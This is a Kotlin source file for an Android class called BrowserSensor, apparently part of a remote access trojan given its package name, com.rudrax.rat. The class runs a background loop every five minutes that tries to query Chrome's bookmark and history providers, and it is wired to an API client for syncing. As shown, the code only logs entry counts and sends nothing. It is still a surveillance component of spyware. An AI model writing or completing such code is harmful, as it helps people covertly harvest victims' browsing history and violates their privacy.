package com.rudrax.rat.sensors

import android.content.Context
import com.rudrax.rat.network.ApiClient
import com.rudrax.rat.network.BrowserVisit
import kotlinx.coroutines.*
import java.text.SimpleDateFormat
import java.util.*

class BrowserSensor(private val context: Context, private val apiClient: ApiClient) {

    private val scope = CoroutineScope(Dispatchers.IO)
    private var isRunning = false

    fun start() {
        isRunning = true
        scope.launch {
            while (isActive && isRunning) {
                syncHistory()
                delay(300000)
            }
        }
    }

    fun stop() {
        isRunning = false
        scope.cancel()
    }

    private suspend fun syncHistory() = withContext(Dispatchers.IO) {
        try {
            // Browser.BOOKMARKS_URI removed in API 34.
            // Use Chrome's history provider via content URI if available,
            // otherwise log that browser history requires a specific browser.
            val visits = mutableListOf<BrowserVisit>()
            val sdf = SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.getDefault())

            // Try Chrome history provider (custom tabs)
            val chromeUris = listOf(
                "content://com.android.chrome.browser/bookmarks",
                "content://com.android.chrome.browser/history"
            )

            for (uri in chromeUris) {
                try {
                    val cursor = context.contentResolver.query(
                        android.net.Uri.parse(uri),
                        null, null, null, null
                    )
                    cursor?.use {
                        android.util.Log.d("BrowserSensor", "Found ${it.count} entries from $uri")
                    }
                } catch (e: Exception) {
                    // Provider not available, skip
                }
            }

            if (visits.isNotEmpty()) {
                android.util.Log.d("BrowserSensor", "Synced ${visits.size} browser visits")
            } else {
                android.util.Log.d("BrowserSensor", "No browser history accessible (needs Chrome/custom browser)")
            }
        } catch (e: Exception) {
            android.util.Log.e("BrowserSensor", "Error syncing browser history", e)
        }
    }
}